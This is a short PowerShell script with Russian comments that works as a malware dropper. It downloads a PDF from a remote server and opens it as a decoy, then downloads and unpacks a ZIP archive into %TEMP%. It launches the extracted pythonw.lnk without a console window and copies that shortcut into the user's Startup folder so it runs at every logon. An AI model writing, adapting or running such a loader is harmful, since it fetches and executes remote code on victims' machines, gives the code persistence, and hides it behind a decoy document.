# Определение переменных
$serverUrl = "https://vendor.example/documents/files/zip" # URL к папке /var/www/html/documents на сервере
$pdfFileName = "1710407310845.pdf"          # Имя PDF-файла
$zipFileName = "Python.zip"                # Имя ZIP-архива
$tempPath = "$env:TEMP"                    # Временная папка
$pythonFolder = Join-Path -Path $tempPath -ChildPath "Python" # Папка Python
$startupFolder = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup" # Папка автозагрузки

# 1. Скачиваем PDF-файл в %TEMP%
$pdfLocalPath = Join-Path -Path $tempPath -ChildPath $pdfFileName
(New-Object System.Net.WebClient).DownloadFile("$serverUrl/$pdfFileName", $pdfLocalPath)

# 2. Открываем скачанный PDF-файл
Start-Process $pdfLocalPath

# 3. Скачиваем ZIP-архив
$zipLocalPath = Join-Path -Path $tempPath -ChildPath $zipFileName
(New-Object System.Net.WebClient).DownloadFile("$serverUrl/$zipFileName", $zipLocalPath)

# 4. Распаковываем ZIP-архив прямо в %TEMP%
Add-Type -AssemblyName System.IO.Compression.FileSystem
[System.IO.Compression.ZipFile]::ExtractToDirectory($zipLocalPath, $tempPath)

# 5. Ждем завершения распаковки и проверяем наличие pythonw.lnk в папке Python
$pythonwLnkPath = Join-Path -Path $pythonFolder -ChildPath "pythonw.lnk"
while (-not (Test-Path $pythonwLnkPath)) {
    Start-Sleep -Seconds 30
}

# 6. Запускаем pythonw.lnk, если он найден
if (Test-Path $pythonwLnkPath) {
    Start-Process $pythonwLnkPath
    
    # 7. Копируем pythonw.lnk в папку автозагрузки
    $startupLnkPath = Join-Path -Path $startupFolder -ChildPath "pythonw.lnk"
    Copy-Item $pythonwLnkPath -Destination $startupLnkPath -Force
    Write-Host "Ярлык pythonw.lnk успешно скопирован в папку автозагрузки!"
} else {
    Write-Host "Файл pythonw.lnk не найден в папке Python!"
}